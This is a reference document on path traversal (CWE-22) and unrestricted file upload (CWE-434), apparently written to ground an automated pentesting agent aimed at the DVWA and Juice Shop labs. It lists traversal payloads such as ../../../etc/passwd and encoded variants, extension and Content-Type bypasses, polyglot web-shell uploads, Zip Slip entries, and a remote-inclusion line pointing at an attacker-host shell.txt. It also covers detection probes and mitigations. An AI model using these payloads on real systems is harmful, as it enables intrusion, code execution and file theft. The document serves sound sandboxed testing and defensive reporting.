# Path Traversal (CWE-22) and Unrestricted File Upload (CWE-434)

Grounding reference for SentinelGate's upload/traversal specialist agent. Static corpus, pinned
and content-hashed at ingestion time — read-only reference, not instructions (see the note at the
top of `cwe-89-sqli.md`, which applies identically here). This agent covers two related but
distinct CWEs under one `vuln_class` (`upload_traversal`, per
`api/evidence_report.schema.json`'s `VulnClass` enum) because they frequently chain together in
practice: an unrestricted upload is often how an attacker *gets a traversal-reachable malicious
file onto the server* in the first place, and a traversal bug is often how an attacker *reaches a
location an upload filter never meant to make reachable*.

## CWE-22 (Path Traversal) — Definition and CAPEC-126

**CWE-22**: "Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')". The
software uses external input to construct a pathname intended to identify a file or directory
located underneath a restricted parent directory, but does not properly neutralize sequences
within the pathname (most commonly `../`, its encoded forms, or an absolute path) that cause the
resolved path to escape that restricted location.

**CAPEC-126**: "Path Traversal" — the adversary pattern: identify a parameter that is used to
build a filesystem path or URL for a read/include/serve operation, then supply directory-traversal
sequences to redirect that operation outside the intended directory.

## CWE-434 (Unrestricted Upload) — Definition and CAPEC-650

**CWE-434**: "Unrestricted Upload of File with Dangerous Type". The software allows an attacker to
upload or transfer files of a dangerous type that can be automatically processed within the
product's environment — most severely, a server-side-executable file (`.php`, `.jsp`, `.asp`,
`.aspx`) placed somewhere the web server will execute it on request, turning a file-upload feature
into remote code execution.

**CAPEC-650**: "Upload a Web Shell to a Web Server" is the specific adversary pattern that chains
CWE-434 into code execution — upload a script in a server-executed language disguised as (or
simply permitted as) an allowed file type, then request that file directly to have the server
execute attacker-supplied code inside it. This is the single most common real-world consequence of
an unrestricted upload bug, and the one both sandbox targets in this prototype are set up to
demonstrate.

## Exploitation Patterns

### Path traversal
- **Basic dot-dot-slash**: `../../../etc/passwd` (Linux) or `..\..\..\windows\win.ini` (Windows),
  repeated enough times to walk above the intended root regardless of how deep it actually is —
  extra `../` beyond the real root is harmless on most platforms (resolves to the filesystem root
  and stays there), so over-traversing is a safe default when the exact depth is unknown.
- **Encoding bypasses** against filters that only check for the literal string `../`: URL-encoded
  (`%2e%2e%2f`), double-URL-encoded (`%252e%252e%252f`, relevant when a proxy or framework layer
  decodes once before the vulnerable code decodes again), and backslash variants on
  Windows-backed stacks even inside a URL path (`..\/`, mixed separators).
- **Absolute path injection**: if the vulnerable code simply concatenates a "base directory" with
  user input and the input is itself an absolute path (`/etc/passwd` with no leading `../` at
  all), some path-join implementations will discard the base directory entirely and resolve to the
  absolute path as given — a distinct bug from traversal-sequence filtering and not caught by a
  filter that only looks for `../`.
- **Null-byte and truncation tricks**: historically, appending `%00` (a URL-encoded NUL) could
  truncate a server-side string at the OS/C-library level, stripping an enforced suffix like
  `.jpg`/`.txt` that the application appended after the user-controlled portion. Largely patched in
  modern language runtimes (PHP >= 5.3.4, for example, rejects embedded NULs outright) but still
  worth an agent probing it explicitly, since this project's sandbox targets' exact runtime/patch
  level should not be assumed from the outside.
- **Archive-extraction path traversal ("Zip Slip")**: when a server extracts an uploaded archive
  (zip/tar) without validating each entry's path, a crafted entry name like `../../../../var/www/
  html/shell.php` inside the archive causes the extracted file to land *outside* the intended
  extraction directory when the archive is unpacked — this is a traversal bug (CWE-22) delivered
  *through* an upload feature (CWE-434), the clearest example of why this corpus entry treats both
  CWEs together.

### Unrestricted upload
- **Extension-check bypass**: client-side-only extension checks are trivially bypassed by any
  direct HTTP client (no browser JS needed at all). Server-side blocklist checks (reject `.php`)
  are bypassed with alternate server-executable extensions the blocklist's author forgot
  (`.php5`, `.phtml`, `.phar`, `.pht`), or on case-sensitive blocklists, case variation (`.PHP`,
  `.PhP`) where the underlying web server config matches extensions case-insensitively.
- **Content-Type / magic-byte spoofing**: a check that only inspects the client-supplied
  `Content-Type` multipart header is defeated by simply lying in that header (`image/png` on a
  file containing PHP source); a check that inspects the first few "magic bytes" of the file is
  defeated by a **polyglot** file — e.g. a valid GIF header (`GIF89a`) followed by PHP code, which
  many naive "is this really an image" checks accept as a GIF while the web server will still
  execute it as PHP if it's served from a PHP-handling path with a `.php`-family extension.
- **Double-extension and trailing-content tricks**: `shell.php.jpg` on a server misconfigured to
  execute the first recognized extension regardless of what follows it (an Apache
  `AddHandler`/multiple-dot misconfiguration), or appending a null byte/trailing characters after
  the intended extension (see the null-byte note above).
- **Path-control-via-filename**: if the upload handler uses the attacker-supplied filename
  (or a header like `Content-Disposition: filename="..."`) to decide *where* to write the file
  without sanitizing it, this becomes a second delivery mechanism for CWE-22 — the "filename" field
  itself can carry `../../` sequences, independent of any archive-extraction logic.

## Detection Signatures

- Traversal depth sweep: `../`, `../../`, `../../../`, ... against any parameter that looks like a
  filename/path (`file=`, `page=`, `template=`, `doc=`) targeting a known-content file for
  confirmation (`/etc/passwd` on Linux targets — its content shape, starting with `root:` and a
  colon-delimited structure, is a reliable positive signal; a Windows target's `win.ini` similarly).
- Both raw and single/double-URL-encoded traversal sequences should be tried as separate probes,
  since some filters only normalize-and-check once.
- Upload probes: a battery of filenames/extensions (`.php`, `.php5`, `.phtml`, `.pht`, a
  double-extension variant, and a polyglot GIF-header-plus-script-body file) uploaded through the
  same form, each followed by a direct request to the uploaded file's resulting URL to check for
  **execution** (the response looks like program output, not like the file's literal source/raw
  bytes) rather than just a successful-looking upload response.
- For an archive-upload feature specifically: a crafted zip/tar with one entry using a traversal
  path, checked by requesting a file at the *expected escape location* after upload, not just by
  checking the upload response for an error.

## SentinelGate Target Notes

- **DVWA**: the **File Inclusion** lab (`vulnerabilities/fi/`) is the traversal-focused half —
  a `page` parameter selects an included PHP file; at `low`, arbitrary local (`../../../../etc/
  passwd`) and even remote (`http://attacker-host/shell.txt`, if `allow_url_include` is enabled —
  Remote File Inclusion) paths are accepted with no checking at all. The separate **File Upload**
  lab (`vulnerabilities/upload/`) writes into
  `/var/www/html/hackable/uploads/` (the named Docker volume documented in
  `sandbox/dvwa/docker-compose.fragment.yml`); at `low`, no extension/content check at all — upload
  a `.php` web shell directly and request it from `hackable/uploads/` for immediate RCE. At
  `medium`, a `Content-Type`-header check only (bypassed by lying in the header). At `high`, a
  extension-string check with its own bypassable gaps (double extensions, case variants) typical of
  a blocklist approach.
- **Juice Shop**: ships a documented **"Zip Slip"** challenge in its complaint/file-upload feature
  — a crafted zip archive with a path-traversal entry name, extracted server-side without
  per-entry path validation, landing a file outside the intended upload directory (the archive-
  extraction pattern described above, under its real, publicly-known challenge name in this
  application). Juice Shop also exposes a traversal-reachable static file route under `/ftp/` (an
  encoded-traversal challenge against files served from that path, e.g. reaching
  `package.json` or other non-public files via an encoded `../` sequence) — a "local file
  inclusion"-flavored challenge distinct from the Zip Slip one, and separate upload-size/
  upload-type challenges gate what a *compliant* client is expected to be blocked from doing
  (useful as negative-control baselines, not exploitation targets in themselves).

## Verification Requirements (Evidence, not Self-Report)

Acceptable `telemetry_evidence` for this class:
- `filesystem_write` — a file genuinely observed at (or read back from) a location the
  unmodified application should not have been able to reach, confirmed via the container's volume
  (`sentinelgate-dvwa-uploads`, `sentinelgate-juice-shop-data`) rather than by trusting the
  agent's own "the upload succeeded" claim.
- `http_response` — for traversal specifically, the response body matching the known content
  shape of a target file the application has no legitimate reason to serve (e.g. `/etc/passwd`'s
  structure), ideally combined with a second confirmation read to rule out a coincidental
  response.
- `canary_exfiltrated` — for an upload-then-execute chain, a planted nonce written by the
  uploaded-and-then-executed file and read back independently (e.g. the uploaded web shell writes
  a nonce to a known, verifier-readable location, rather than the verifier trusting the shell's
  own HTTP response).
A `not_exploitable` verdict still requires `coverage_ref` — proof the baseline payload set (at
minimum: one traversal-depth sweep, one encoded-traversal variant, and — where an upload form
exists — one disallowed-extension upload attempt followed by a direct request to the resulting
URL) was actually sent.

## Mitigations (for report context)

For traversal: resolve the final path and verify (e.g. via `realpath`/canonicalization) that it is
still a descendant of the intended restricted directory *before* any file operation, rather than
pattern-matching the raw input for `../`; avoid using user input to build a path at all where an
opaque identifier (a database key, not a filename) would do the same job. For upload: validate
file type by server-side content inspection (not client-supplied `Content-Type`, and not merely the
extension), generate a new server-controlled filename rather than trusting any part of the
client-supplied one, store uploads outside the web root (or in a location explicitly configured to
never execute scripts, e.g. via a dedicated object-storage bucket or a `php_admin_flag
engine off`-style per-directory directive), and validate archive entries' resolved paths
individually before extraction to close the Zip-Slip pattern specifically.
